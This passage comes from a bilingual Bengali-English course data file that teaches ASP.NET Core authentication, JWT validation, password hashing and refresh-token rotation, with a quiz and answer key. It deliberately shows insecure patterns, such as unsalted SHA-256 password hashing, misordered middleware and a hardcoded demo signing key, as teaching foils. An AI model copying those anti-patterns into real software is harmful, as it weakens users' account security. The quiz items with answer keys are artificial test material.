public sealed class MinimumTenureRequirement(int minYears) : IAuthorizationRequirement
{
    public int MinYears { get; } = minYears;
}

public sealed class MinimumTenureHandler : AuthorizationHandler<MinimumTenureRequirement>
{
    protected override Task HandleRequirementAsync(
        AuthorizationHandlerContext context,
        MinimumTenureRequirement requirement)
    {
        if (int.TryParse(context.User.FindFirstValue("tenure_years"), out int years)
            && years >= requirement.MinYears)
        {
            context.Succeed(requirement);
        }
        return Task.CompletedTask;
    }
}`,
        note: {
          bn: "প্রোডাকশনে `refresh_token`-এর কাঁচা মান ডেটাবেসে না রেখে তার SHA-256 হ্যাশ সংরক্ষণ করো, প্রতিবার `/refresh` কলে পুরনোটি বাতিল করে নতুন রিফ্রেশ টোকেন দাও (Rotation), আর বাতিল টোকেন পুনরায় ব্যবহৃত হলে ওই ইউজারের সব সেশন রিভোক করো!",
          en: "In production, store only a SHA-256 hash of each refresh token in your database, rotate it on every `/refresh` call, and revoke the entire token family if a previously used refresh token is replayed.",
        },
        runCmd: "dotnet run",
      },
    },
    keyTakeaways: [
      {
        title: { bn: "401 = চিনি না (Authentication), 403 = অনুমতি নেই (Authorization)", en: "401 = Unauthenticated; 403 = Forbidden (Unauthorized)" },
        detail: {
          bn: "Authentication ইউজারের `ClaimsPrincipal` তৈরি করে; Authorization সেই ক্লেইমগুলোকে Policy ও `IAuthorizationRequirement`-এর বিপরীতে যাচাই করে।",
          en: "Authentication establishes `HttpContext.User`; Authorization evaluates policies and requirements against that principal.",
        },
      },
      {
        title: { bn: "পাসওয়ার্ডের জন্য কখনো SHA-256 নয় — Identity `PasswordHasher<T>` (PBKDF2 + Salt)", en: "Never hash passwords with plain SHA-256—use Identity `PasswordHasher<T>`" },
        detail: {
          bn: "র‍্যান্ডম সল্ট ও ৬ লাখ ইটারেশনের PBKDF2-HMAC-SHA512 অফলাইন ব্রুট-ফোর্স ও রেইনবো টেবিল আক্রমণ ঠেকায়।",
          en: "Per-user random salts and 600,000-iteration PBKDF2-HMAC-SHA512 make offline cracking orders of magnitude slower.",
        },
      },
      {
        title: { bn: "JWT পেলোড সাইন করা, এনক্রিপ্টেড নয় + `TokenValidationParameters` কঠোর রাখো", en: "JWT payloads are readable by anyone; enforce strict `TokenValidationParameters`" },
        detail: {
          bn: "`ValidateIssuer`, `ValidateAudience`, `ValidateLifetime`, `ValidateIssuerSigningKey`, এবং `ValidAlgorithms` — পাঁচটিই সবসময় চালু রাখো।",
          en: "Always enforce `ValidateIssuer`, `ValidateAudience`, `ValidateLifetime`, `ValidateIssuerSigningKey`, and an explicit `ValidAlgorithms` allowlist.",
        },
      },
      {
        title: { bn: "স্বল্পমেয়াদী Access Token + Rotating `HttpOnly` Refresh Token কুকি", en: "Short-lived Access Token + Rotating `HttpOnly` Refresh Token Cookie" },
        detail: {
          bn: "ব্রাউজারে `localStorage`-এ টোকেন রাখলে XSS অ্যাটাক মুহূর্তেই চুরি করে নেয়; `HttpOnly; Secure; SameSite=Strict` কুকি জাভাস্ক্রিপ্ট থেকে সম্পূর্ণ আড়ালে থাকে।",
          en: "JavaScript XSS immediately steals tokens from `localStorage`. Keeping rotating refresh tokens in `HttpOnly; Secure; SameSite=Strict` cookies blocks script exfiltration.",
        },
      },
    ],
    tradeoffs: [],
    quiz: [
      {
        id: "cs-auth-q1",
        question: {
          bn: "`Program.cs`-এ `app.UseAuthorization()` আগে লিখে তারপরে `app.UseAuthentication()` লিখলে কী ঘটবে?",
          en: "What happens if you call `app.UseAuthorization()` BEFORE `app.UseAuthentication()` in `Program.cs`?",
        },
        options: [
          { bn: "ASP.NET Core নিজে থেকেই ক্রম ঠিক করে নেয়", en: "ASP.NET Core automatically reorders them" },
          { bn: "Authorization চলার সময় `HttpContext.User` অ্যানোনিমাস থাকে, তাই বৈধ JWT পাঠালেও সব প্রটেক্টেড এন্ডপয়েন্ট `401 Unauthorized` দেবে!", en: "`HttpContext.User` is still anonymous when Authorization runs, so every protected endpoint rejects valid JWTs with `401 Unauthorized`!" },
          { bn: "সবাই Admin হয়ে যাবে", en: "Everyone is promoted to Admin" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "মিডলওয়্যার ক্রম অত্যন্ত গুরুত্বপূর্ণ: আগে `UseAuthentication()` টোকেন যাচাই করে `HttpContext.User` তৈরি করবে, তারপর `UseAuthorization()` সেই ইউজারের অনুমতি যাচাই করবে।",
          en: "Middleware runs sequentially: `UseAuthentication()` must populate `HttpContext.User` before `UseAuthorization()` inspects it.",
        },
      },
      {
        id: "cs-auth-q2",
        question: {
          bn: "ব্রাউজারের `localStorage`-এ JWT Refresh বা Access Token সংরক্ষণ করা কেন বড় সিকিউরিটি ঝুঁকি?",
          en: "Why is storing JWT access or refresh tokens in browser `localStorage` considered a severe security risk?",
        },
        options: [
          { bn: "`localStorage` মাত্র ১০০ বাইট ডেটা রাখতে পারে", en: "`localStorage` only holds 100 bytes" },
          { bn: "অ্যাপে বা কোনো থার্ড-পার্টি স্ক্রিপ্টে একটিমাত্র **XSS (Cross-Site Scripting)** দুর্বলতা থাকলেই আক্রমণকারীর জাভাস্ক্রিপ্ট `localStorage.getItem(...)` পড়ে টোকেন চুরি করে নিতে পারে", en: "Any **XSS** vulnerability in your app or a third-party script can execute `localStorage.getItem(...)` and exfiltrate the token directly" },
          { bn: "`localStorage` HTTPS-এ কাজ করে না", en: "`localStorage` does not work over HTTPS" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "`HttpOnly; Secure; SameSite=Strict` কুকি ব্রাউজারের `document.cookie` বা জাভাস্ক্রিপ্ট থেকে পড়া অসম্ভব, তাই XSS হলেও রিফ্রেশ টোকেন সরাসরি চুরি করা যায় না।",
          en: "`HttpOnly` cookies are invisible to `document.cookie` and JavaScript, denying XSS scripts direct access to long-lived credentials.",
        },
      },
      {
        id: "cs-auth-q3",
        question: {
          bn: "একজন ডেভেলপার পাসওয়ার্ড সেভ করতে `SHA256.HashData(...)` ব্যবহার করছে। এর বদলে ASP.NET Core Identity-র `PasswordHasher<T>` (PBKDF2 + Salt) কেন অপরিহার্য?",
          en: "Why is ASP.NET Core Identity's `PasswordHasher<T>` (salted PBKDF2) far safer than hashing passwords directly with `SHA256.HashData(...)`?",
        },
        options: [
          { bn: "SHA-256 খুব ধীরগতির", en: "SHA-256 is too slow" },
          { bn: "SHA-256 অত্যন্ত দ্রুত (GPU-তে বিলিয়ন হ্যাশ/সেকেন্ড) এবং সল্ট না থাকায় একই পাসওয়ার্ডের একই হ্যাশ হয়; আর PBKDF2 প্রতি ইউজারে আলাদা র‍্যান্ডম Salt ও ৬ লাখ ইটারেশন যোগ করে ব্রুট-ফোর্সকে অকার্যকর করে", en: "Unsalted SHA-256 is blazingly fast on GPUs and vulnerable to rainbow tables, whereas Identity uses unique random salts plus 600,000 PBKDF2-HMAC-SHA512 iterations to throttle brute-force cracking" },
          { bn: "SHA-256 ডিক্রিপ্ট করে মূল পাসওয়ার্ড বের করা যায়", en: "SHA-256 is reversible encryption" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "পাসওয়ার্ড হ্যাশিংয়ের জন্য ইচ্ছাকৃতভাবে ধীর (key-stretching) অ্যালগরিদম যেমন PBKDF2, Argon2id বা bcrypt এবং প্রতি পাসওয়ার্ডে ইউনিক Salt অপরিহার্য।",
          en: "Password hashing requires slow, salted key-derivation functions (PBKDF2, Argon2id, bcrypt) specifically designed to defeat GPU cracking rigs.",
        },
      },
      {
        id: "cs-auth-q4",
        question: {
          bn: "JWT-এর `Payload` অংশ সম্পর্কে কোন বিবৃতিটি **সত্য**?",
          en: "Which statement about a standard signed JWT (JWS) `Payload` is **TRUE**?",
        },
        options: [
          { bn: "পেলোড AES-256 দিয়ে এনক্রিপ্টেড থাকে তাই কেউ পড়তে পারে না", en: "The payload is AES-256 encrypted so clients cannot inspect it" },
          { bn: "পেলোড শুধু Base64Url-এনকোডেড ও **সাইন করা** — যে কেউ তা ডিকোড করে পড়তে পারে, কিন্তু সিগনেচার কী ছাড়া পরিবর্তন (tamper) করতে পারে না", en: "The payload is only Base64Url-encoded and **signed**—anyone can decode and read it, but nobody can tamper with it without invalidating the signature" },
          { bn: "সার্ভারের ডেটাবেস ছাড়া JWT-এর মেয়াদ (`exp`) যাচাই করা যায় না", en: "The `exp` claim cannot be checked without querying a database" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "স্ট্যান্ডার্ড JWT (JWS) ইন্টেগ্রিটি দেয়, গোপনীয়তা নয়! তাই JWT ক্লেইমে কখনো পাসওয়ার্ড, ক্রেডিট কার্ড বা সংবেদনশীল প্রাইভেট ডেটা রাখবে না।",
          en: "Standard JWTs guarantee integrity and authenticity, not confidentiality. Never store sensitive secrets inside JWT claims.",
        },
      },
      {
        id: "cs-auth-q5",
        question: {
          bn: "`TokenValidationParameters`-এ `ValidAlgorithms = [SecurityAlgorithms.HmacSha256]` (বা `RsaSha256`) নির্ধারণ করা কেন গুরুত্বপূর্ণ?",
          en: "Why is setting an explicit `ValidAlgorithms` allowlist on `TokenValidationParameters` an important security defense?",
        },
        options: [
          { bn: "এটি JWT-এর সাইজ অর্ধেক করে দেয়", en: "It shrinks the JWT size in half" },
          { bn: "এটি `alg: none` বা অ্যালগরিদম কনফিউশন আক্রমণ (যেমন RS256 পাবলিক কী দিয়ে HS256 টোকেন জাল করা) থেকে রক্ষা করে", en: "It prevents `alg: none` and algorithm-confusion attacks (such as tricking an RS256 verifier into accepting an HS256 token signed with the public key)" },
          { bn: "এটি কুকি এনক্রিপ্ট করে", en: "It encrypts browser cookies" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "অ্যালগরিদম অ্যালাউলিস্ট না থাকলে দুর্বল বা ভুল কনফিগার করা ভ্যারিফায়ার আক্রমণকারীর পাঠানো `alg` হেডার বিশ্বাস করে সিগনেচার বাইপাস করতে পারে। .NET-এর `JwtBearer` ডিফল্টে `alg: none` ব্লক করে, তবুও স্পষ্ট `ValidAlgorithms` দেওয়া ডিফেন্স-ইন-ডেপথ বেস্ট প্র্যাকটিস।",
          en: "Pinning `ValidAlgorithms` ensures the server never trusts an attacker-controlled JWT header algorithm, closing algorithm-downgrade and key-confusion classes of bugs.",
        },
      },
    ],
    furtherReading: [
      {
        title: "Overview of ASP.NET Core Authentication",
        author: "Microsoft Learn",
        section: { bn: "Authentication handlers, ClaimsPrincipal & middleware order", en: "Authentication handlers, ClaimsPrincipal & middleware order" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/security/authentication/",
      },
      {
        title: "Policy-Based Authorization in ASP.NET Core",
        author: "Microsoft Learn",
        section: { bn: "AddPolicy, IAuthorizationRequirement & custom AuthorizationHandler", en: "AddPolicy, IAuthorizationRequirement & custom AuthorizationHandler" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/security/authorization/policies",
      },
      {
        title: "Introduction to Identity on ASP.NET Core",
        author: "Microsoft Learn",
        section: { bn: "PasswordHasher<TUser>, salted PBKDF2 & account security", en: "PasswordHasher<TUser>, salted PBKDF2 & account security" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/security/authentication/identity",
      },
      {
        title: "Configure JWT Bearer Authentication in ASP.NET Core",
        author: "Microsoft Learn",
        section: { bn: "JwtBearerOptions & TokenValidationParameters", en: "JwtBearerOptions & TokenValidationParameters" },
        isFree: true,
        url: "https://learn.microsoft.com/en-us/aspnet/core/security/authentication/configure-jwt-bearer-authentication",
      },
    ],
    deepChapter: {
      primer: {
        title: {
          bn: "ASP.NET Core সিকিউরিটির ৫টি স্তম্ভ",
          en: "5 Pillars of ASP.NET Core Authentication & Authorization",
        },
        intro: {
          bn: "যেকোনো ওয়েব API সুরক্ষিত করতে নিচের ৫টি ধারণার মধ্যে পরিষ্কার পার্থক্য জানা বাধ্যতামূলক।",
          en: "Master these five security primitives before shipping any endpoint to the public internet.",
        },
        terms: [
          {
            term: "Authentication vs. Authorization",
            meaning: {
              bn: "Authentication = পরিচয় প্রমাণ (`401`); Authorization = অনুমতি যাচাই (`403`)।",
              en: "Authentication proves who you are (`401`); Authorization decides what you may do (`403`).",
            },
          },
          {
            term: "`ClaimsPrincipal` & Claims",
            meaning: {
              bn: "লগইন করা ইউজারের পরিচয়পত্র যেখানে `sub`, `email`, `role`, `tenant_id`-এর মতো কী-ভ্যালু তথ্য থাকে।",
              en: "The runtime identity object attached to `HttpContext.User`, carrying key-value assertions (`Claims`) about the caller.",
            },
          },
          {
            term: "Policy & `IAuthorizationRequirement`",
            meaning: {
              bn: "নামযুক্ত অথরাইজেশন নিয়ম যা ক্লেইম, রোল এবং কাস্টম বিজনেস হ্যান্ডলার একত্র করে।",
              en: "Named authorization rules combining claim checks and custom testable `AuthorizationHandler<T>` logic.",
            },
          },
          {
            term: "Salted PBKDF2 (`PasswordHasher<T>`)",
            meaning: {
              bn: "ASP.NET Core Identity-র পাসওয়ার্ড হ্যাশিং ইঞ্জিন (র‍্যান্ডম Salt + 600,000 ইটারেশন PBKDF2-HMAC-SHA512)।",
              en: "ASP.NET Core Identity's built-in password hasher using unique random salts and 600,000-iteration PBKDF2-HMAC-SHA512.",
            },
          },
          {
            term: "Access Token + Rotating `HttpOnly` Refresh Token",
            meaning: {
              bn: "৫–১৫ মিনিটের JWT Access Token এবং জাভাস্ক্রিপ্ট থেকে আড়াল করা `HttpOnly; Secure; SameSite=Strict` Refresh কুকি।",
              en: "Short-lived JWT access tokens paired with XSS-resistant, server-tracked rotating refresh cookies.",
            },
          },
        ],
      },
      naiveExample: {
        heading: {
          bn: "নিরাপত্তাহীন কোড: প্লেইন SHA-256 পাসওয়ার্ড + কাঁচা রোল চেক + দুর্বল JWT সেটআপ",
          en: "Insecure Pattern: Unsalted SHA-256 Passwords + Hardcoded Checks + Weak JWT Setup",
        },
        intro: {
          bn: "নিচের উদাহরণটি দেখায় কীভাবে তাড়াহুড়ো করে অথেনটিকেশন বানালে একই সাথে ৩টি গুরুতর OWASP দুর্বলতা ঢুকে পড়ে।",
          en: "Look at how rushing auth introduces three classic OWASP vulnerabilities at once—even when the code compiles and appears to 'work'.",
        },
        lang: "csharp",
        code: `using System.Security.Cryptography;
using System.Text;

// ANTI-PATTERN 1: Unsalted fast SHA-256 -> identical passwords produce identical hashes!
static string HashNaive(string password) =>
    Convert.ToHexString(SHA256.HashData(Encoding.UTF8.GetBytes(password)));

string aliceHash = HashNaive("Summer2026!");
string bobHash   = HashNaive("Summer2026!");

Console.WriteLine($"Same hash leaked? {aliceHash == bobHash}");
Console.WriteLine($"Hash: {aliceHash[..16]}...");`,
        output: `Same hash leaked? True
Hash: 9F4E1B2A7C8D3E10...`,
        whyItFailed: [
          {
            bn: "অ্যালিস আর বব একই পাসওয়ার্ড দেওয়ায় দুজনের হ্যাশ হুবহু এক (`True`)! ডেটাবেস লিক হলে হ্যাকার সাথে সাথেই বুঝে যাবে কার কার পাসওয়ার্ড এক, আর প্রি-কম্পিউটেড রেইনবো টেবিলে সেকেন্ডের মধ্যে ভেঙে ফেলবে।",
            en: "Without a unique per-user salt, identical passwords yield identical hashes—exposing password reuse and enabling instant rainbow-table lookups.",
          },
          {
            bn: "SHA-256 তৈরি হয়েছে ফাইল চেকসামের মতো দ্রুত কাজের জন্য; আধুনিক GPU সেকেন্ডে বিলিয়ন SHA-256 ট্রাই করতে পারে, তাই পাসওয়ার্ডের জন্য এটি সম্পূর্ণ অনুপযুক্ত।",
            en: "SHA-256 is optimized for speed, not password defense; modern GPUs brute-force unsalted SHA-256 digests billions of times per second.",
          },
        ],
      },
      microSteps: [
        {
          stepTitle: {
            bn: "ধাপ ১: ASP.NET Core Identity `PasswordHasher<T>` দিয়ে Salted PBKDF2 হ্যাশিং",
            en: "Step 1: Salted PBKDF2 Password Hashing With `PasswordHasher<T>`",
          },
          explain: {
            bn: "একই পাসওয়ার্ড দুবার হ্যাশ করে দেখো — প্রতিবার আলাদা র‍্যান্ডম Salt যোগ হওয়ায় সম্পূর্ণ ভিন্ন হ্যাশ তৈরি হয়, তবু `VerifyHashedPassword` সঠিকভাবে `Success` দেয়!",
            en: "Hash the exact same password twice with `PasswordHasher<T>` and verify both produce unique salted hashes that validate cleanly.",
          },
          lang: "csharp",
          code: `using Microsoft.AspNetCore.Identity;

public sealed record Account(string Email);

var hasher = new PasswordHasher<Account>();
var alice = new Account("alice@example.com");
var bob = new Account("bob@example.com");

string hash1 = hasher.HashPassword(alice, "Summer2026!");
string hash2 = hasher.HashPassword(bob, "Summer2026!");

var ok = hasher.VerifyHashedPassword(alice, hash1, "Summer2026!");
var wrong = hasher.VerifyHashedPassword(alice, hash1, "WrongPass");

Console.WriteLine($"Hashes identical? {hash1 == hash2}");
Console.WriteLine($"Valid check:      {ok}");
Console.WriteLine($"Wrong check:      {wrong}");`,
          output: `Hashes identical? False
Valid check:      Success
Wrong check:      Failed`,
          breakdown: [
            {
              bn: "একই পাসওয়ার্ড হওয়া সত্ত্বেও `hash1 == hash2` হলো `False` — কারণ প্রতিবার নতুন ১২৮-বিট ক্রিপ্টোগ্রাফিক Salt তৈরি হয়েছে।",
              en: "Unique random salts ensure two users with the same password never share a hash.",
            },
            {
              bn: "যদি ভবিষ্যতে .NET ইটারেশন কাউন্ট বাড়ায়, তবে `VerifyHashedPassword` রিটার্ন করবে `SuccessRehashNeeded` — তখন লগইনের সময়ই ইউজারের হ্যাশ আপগ্রেড করে সেভ করে দাও!",
              en: "When .NET upgrades iteration defaults, `VerifyHashedPassword` returns `SuccessRehashNeeded` so you can transparently rehash on the user's next login.",
            },
          ],
        },
        {
          stepTitle: {
            bn: "ধাপ ২: JWT তৈরি করা ও `TokenValidationParameters` দিয়ে কঠোর যাচাই",
            en: "Step 2: Issuing a Signed JWT & Verifying With Strict `TokenValidationParameters`",
          },
          explain: {
            bn: "HS256 কী দিয়ে স্বল্পমেয়াদী JWT তৈরি করো এবং `JwtSecurityTokenHandler` দিয়ে Issuer, Audience, Lifetime, এবং `ValidAlgorithms` যাচাই করো।",
            en: "Mint a short-lived HS256 JWT and validate its issuer, audience, lifetime, signing key, and allowed algorithm.",
          },
          lang: "csharp",
          code: `using System.IdentityModel.Tokens.Jwt;
using System.Security.Claims;
using System.Text;
using Microsoft.IdentityModel.Tokens;

var key = new SymmetricSecurityKey(Encoding.UTF8.GetBytes("Super-Strong-32-Byte-Secret-Key-99!"));
var creds = new SigningCredentials(key, SecurityAlgorithms.HmacSha256);

var token = new JwtSecurityToken(
    issuer: "https://auth.demo.local",
    audience: "demo-api",
    claims: [new Claim(JwtRegisteredClaimNames.Sub, "user-42"), new Claim("plan", "pro")],
    expires: DateTime.UtcNow.AddMinutes(10),
    signingCredentials: creds);

var handler = new JwtSecurityTokenHandler();
string jwt = handler.WriteToken(token);

var principal = handler.ValidateToken(jwt, new TokenValidationParameters
{
    ValidateIssuer = true,
    ValidIssuer = "https://auth.demo.local",
    ValidateAudience = true,
    ValidAudience = "demo-api",
    ValidateLifetime = true,
    ValidateIssuerSigningKey = true,
    IssuerSigningKey = key,
    ValidAlgorithms = [SecurityAlgorithms.HmacSha256],
    ClockSkew = TimeSpan.FromSeconds(30)
}, out _);

Console.WriteLine($"Authenticated: {principal.Identity?.IsAuthenticated}");
Console.WriteLine($"Plan Claim:    {principal.FindFirst("plan")?.Value}");`,
          output: `Authenticated: True
Plan Claim:    pro`,
          breakdown: [
            {
              bn: "ডিফল্ট `ClockSkew` ৫ মিনিট থাকে — প্রোডাকশনে স্বল্পমেয়াদী টোকেনের জন্য এটি `30` সেকেন্ডে নামিয়ে আনা ভালো।",
              en: "The default `ClockSkew` is 5 minutes; tightening it to 30 seconds keeps short-lived token expiration accurate.",
            },
            {
              bn: "অ্যাসিমেট্রিক সাইন (`RS256` / `ES256`) ব্যবহার করলে শুধু Auth সার্ভারের কাছে প্রাইভেট কী থাকে আর বাকি সব মাইক্রোসার্ভিস শুধু পাবলিক কী (`JWKS`) দিয়ে ভ্যারিফাই করতে পারে!",
              en: "In multi-service architectures, asymmetric `RS256`/`ES256` lets only the auth server hold the private key while APIs verify tokens using the public JWKS endpoint.",
            },
          ],
        },
        {
          stepTitle: {
            bn: "ধাপ ৩: Claims + Policy-Based Authorization (`IAuthorizationRequirement`)",
            en: "Step 3: Policy-Based Authorization With Custom `IAuthorizationRequirement`",
          },
          explain: {
            bn: "রিসোর্স-ভিত্তিক বা কমপ্লেক্স শর্তের জন্য একটি `IAuthorizationRequirement` ও `AuthorizationHandler<T>` লেখো যাতে বিজনেস রুল এন্ডপয়েন্ট থেকে আলাদা ও ইউনিট-টেস্টযোগ্য থাকে।",
            en: "Build a custom `IAuthorizationRequirement` and `AuthorizationHandler<T>` to enforce reusable business authorization rules cleanly.",
          },
          lang: "csharp",
          code: `using System.Security.Claims;
using Microsoft.AspNetCore.Authorization;

public sealed class ProPlanRequirement : IAuthorizationRequirement;

public sealed class ProPlanHandler : AuthorizationHandler<ProPlanRequirement>
{
    protected override Task HandleRequirementAsync(
        AuthorizationHandlerContext context,
        ProPlanRequirement requirement)
    {
        if (context.User.HasClaim("plan", "pro") &&
            context.User.HasClaim("email_verified", "true"))
        {
            context.Succeed(requirement);
        }
        return Task.CompletedTask;
    }
}

// Evaluate directly in a unit test (no HTTP server required!):
var user = new ClaimsPrincipal(new ClaimsIdentity(
    [new Claim("plan", "pro"), new Claim("email_verified", "true")], "Bearer"));
var req = new ProPlanRequirement();
var ctx = new AuthorizationHandlerContext([req], user, resource: null);
await new ProPlanHandler().HandleAsync(ctx);

Console.WriteLine($"Policy Succeeded: {ctx.HasSucceeded}");`,
          output: `Policy Succeeded: True`,
          breakdown: [
            {
              bn: "খেয়াল করো: শর্ত না মিললে `context.Fail()` ডাকার প্রয়োজন নেই (যদি না তুমি অন্য হ্যান্ডলারকেও ব্লক করতে চাও) — শুধু `context.Succeed(requirement)` না ডাকলেই পলিসি ব্যর্থ হয়।",
              en: "Do not call `context.Fail()` unless you explicitly want to veto other handlers for the same requirement; simply returning without `Succeed` denies access.",
            },
            {
              bn: "এই হ্যান্ডলারটিকে সাধারণ ইউনিট টেস্টে মাত্র ৪ লাইনে টেস্ট করা যাচ্ছে!",
              en: "Custom authorization handlers can be unit-tested in isolation without spinning up `WebApplicationFactory`.",
            },
          ],
        },
        {
          stepTitle: {
            bn: "ধাপ ৪: Rotating Refresh Token + `HttpOnly; Secure; SameSite=Strict` কুকি",
            en: "Step 4: Rotating Refresh Tokens in `HttpOnly` Cookies & Reuse Detection",
          },
          explain: {
            bn: "রিফ্রেশ টোকেনের কাঁচা স্ট্রিং কখনো ডেটাবেসে সেভ না করে তার SHA-256 হ্যাশ সংরক্ষণ করো, আর প্রতিবার রিফ্রেশে পুরনোটিকে `Revoked` করে নতুন টোকেন দাও।",
            en: "Store only SHA-256 hashes of opaque refresh tokens, rotate them on every refresh, and flag reuse of a revoked token as theft.",
          },
          lang: "csharp",
          code: `using System.Security.Cryptography;
using System.Text;

static string GenerateOpaqueToken() =>
    Convert.ToBase64String(RandomNumberGenerator.GetBytes(32));

static string HashToken(string rawToken) =>
    Convert.ToHexString(SHA256.HashData(Encoding.UTF8.GetBytes(rawToken)));

// Issue initial token and store ONLY its hash in DB
string tokenV1 = GenerateOpaqueToken();
string storedHashV1 = HashToken(tokenV1);
bool isRevokedV1 = false;

// On /auth/refresh: validate hash, revoke V1, issue V2
bool validRefresh = !isRevokedV1 && CryptographicOperations.FixedTimeEquals(
    Encoding.UTF8.GetBytes(HashToken(tokenV1)),
    Encoding.UTF8.GetBytes(storedHashV1));

isRevokedV1 = true;
string tokenV2 = GenerateOpaqueToken();

Console.WriteLine($"V1 Refresh Valid: {validRefresh}");
Console.WriteLine($"Rotated to new token: {tokenV2 != tokenV1}");`,
          output: `V1 Refresh Valid: True
Rotated to new token: True`,
          breakdown: [
            {
              bn: "রিফ্রেশ টোকেন নিজেই ২৫৬-বিট হাই-এন্ট্রপি র‍্যান্ডম বাইট হওয়ায় এর হ্যাশিংয়ে SHA-256 নিরাপদ (এটি মানুষের দেওয়া ছোট পাসওয়ার্ড নয়!)।",
              en: "Because opaque refresh tokens already have 256 bits of cryptographic entropy, SHA-256 hashing for DB lookup is safe (unlike low-entropy human passwords).",
            },
            {
              bn: "যদি কেউ ইতোমধ্যে রিভোকড `tokenV1` আবার পাঠায়, তবে বুঝবে টোকেন চুরি হয়েছে — সাথে সাথেই ওই ইউজারের সব সেশন রিভোক করে দাও!",
              en: "If a revoked refresh token is ever replayed, treat the token family as compromised and revoke all active refresh tokens for that user.",
            },
          ],
        },
      ],
      symbolWarning: {
        title: {
          bn: "Auth, Policy ও Cookie ফ্ল্যাগ কুইক চিটশিট",
          en: "Auth, Policy & Secure Cookie Flags Cheat Sheet",
        },
        items: [
          {
            symbol: "UseAuthentication() -> UseAuthorization()",
            context: { bn: "মিডলওয়্যার ক্রম", en: "Middleware order" },
            meaning: {
              bn: "আগে পরিচয় নির্ধারণ, পরে অনুমতি যাচাই — উল্টো হলে সব প্রটেক্টেড রুট `401` দেবে।",
              en: "Identity must be established before permissions are evaluated; reversing breaks all protected routes.",
            },
          },
          {
            symbol: "HttpOnly; Secure; SameSite=Strict",
            context: { bn: "Refresh কুকি ফ্ল্যাগ", en: "Refresh cookie flags" },
            meaning: {
              bn: "`HttpOnly` = JS পড়তে পারবে না (XSS প্রতিরক্ষা), `Secure` = শুধু HTTPS, `SameSite=Strict` = CSRF প্রতিরক্ষা।",
              en: "`HttpOnly` blocks JS reads (XSS), `Secure` requires HTTPS, and `SameSite=Strict` blocks cross-site CSRF.",
            },
          },
          {
            symbol: "ValidAlgorithms",
            context: { bn: "TokenValidationParameters", en: "TokenValidationParameters" },
            meaning: {
              bn: "শুধুমাত্র অনুমোদিত সিগনেচার অ্যালগরিদম (`HS256`/`RS256`) গ্রহণ করে — `alg: none` ও কী-কনফিউশন আটকায়।",
              en: "Allowlists exact signing algorithms to prevent `alg: none` and algorithm-confusion attacks.",
            },
          },
          {
            symbol: "RequireAuthorization(\"Policy\")",
            context: { bn: "Minimal API / Route Group", en: "Minimal API / Route Group" },
            meaning: {
              bn: "এন্ডপয়েন্ট বা পুরো `MapGroup`-এ নামযুক্ত অথরাইজেশন পলিসি প্রয়োগ করে।",
              en: "Enforces a named authorization policy on an endpoint or across an entire `MapGroup`.",
            },
          },
        ],
      },
      expressionInspector: [
        {
          expr: "user.FindFirstValue(ClaimTypes.NameIdentifier)",
          type: "string?",
          value: "Extracts authenticated user ID",
          explanation: {
            bn: "লগইন করা ইউজারের ইউনিক আইডি বের করে — কখনোই ক্লায়েন্টের পাঠানো JSON বডি থেকে `userId` বিশ্বাস করবে না!",
            en: "Always derive the acting user ID from the verified `ClaimsPrincipal`, never from a client-supplied JSON field (prevents IDOR).",
          },
        },
        {
          expr: "PasswordVerificationResult.SuccessRehashNeeded",
          type: "enum PasswordVerificationResult",
          value: "Password matched, upgrade hash format",
          explanation: {
            bn: "পাসওয়ার্ড ঠিক আছে কিন্তু পুরনো ইটারেশন কাউন্টে হ্যাশ করা — লগইনের সময়ই নতুন করে হ্যাশ করে ডেটাবেস আপডেট করো।",
            en: "Signals that the password verified against an older iteration count and should be re-hashed and saved immediately.",
          },
        },
        {
          expr: "ValidAlgorithms = [SecurityAlgorithms.HmacSha256]",
          type: "IEnumerable<string>",
          value: "Allows only HS256 signatures",
          explanation: {
            bn: "আক্রমণকারী `alg: none` বা অন্য কোনো অ্যালগরিদম বসিয়ে টোকেন পাঠালে সাথে সাথেই প্রত্যাখ্যান হয়।",
            en: "Rejects any token whose header specifies an unexpected signing algorithm.",
          },
        },
        {
          expr: "SameSite = SameSiteMode.Strict",
          type: "CookieOptions",
          value: "Never sent on cross-site requests",
          explanation: {
            bn: "অন্য কোনো ওয়েবসাইট থেকে ফর্ম বা ইমেজ রিকোয়েস্ট পাঠিয়ে CSRF আক্রমণ করা বন্ধ করে।",
            en: "Prevents browsers from attaching the refresh cookie on cross-site requests, stopping CSRF.",
          },
        },
      ],
      walkthroughTitle: {
        bn: "Auth ও JWT-এর ৩টি মারাত্মক সিকিউরিটি ফাঁদ",
        en: "3 Critical Authentication & JWT Security Traps",
      },
      traps: [
        {
          title: {
            bn: "Trap 1: `UseAuthentication()` ভুলে যাওয়া বা `UseAuthorization()`-এর পরে লেখা",
            en: "Trap 1: Missing or Misordered `UseAuthentication()` Middleware",
          },
          severity: "security",
          lang: "csharp",
          incorrectCode: `var app = builder.Build();

// BUG: Authorization runs BEFORE Authentication has read the Bearer token!
app.UseAuthorization();
app.UseAuthentication();

app.MapGet("/api/me", () => "secret").RequireAuthorization();`,
          errorOutput: `HTTP/1.1 401 Unauthorized
WWW-Authenticate: Bearer   (Even with a 100% valid Authorization: Bearer <jwt> header!)`,
          correctCode: `var app = builder.Build();

// FIX: Always authenticate first, then authorize!
app.UseAuthentication();
app.UseAuthorization();

app.MapGet("/api/me", () => "secret").RequireAuthorization();`,
          explanation: {
            bn: "আগে `UseAuthentication()` `Authorization: Bearer ...` হেডার পার্স করে `HttpContext.User` সেট করবে; তারপর `UseAuthorization()` পলিসি যাচাই করবে। ক্রম উল্টো হলে প্রতিটি রিকোয়েস্ট অ্যানোনিমাস দেখায়।",
            en: "`UseAuthentication()` populates `HttpContext.User`. Placing `UseAuthorization()` ahead of it causes every authenticated caller to be treated as anonymous.",
          },
        },
        {
          title: {
            bn: "Trap 2: JWT টোকেন `localStorage`-এ রাখা বনাম `HttpOnly` কুকি",
            en: "Trap 2: Storing Long-Lived JWTs in `localStorage` Instead of `HttpOnly` Cookies",
          },
          severity: "security",
          lang: "csharp",
          incorrectCode: `// BUG: Returning a 30-day JWT in JSON body so SPA saves it in localStorage!
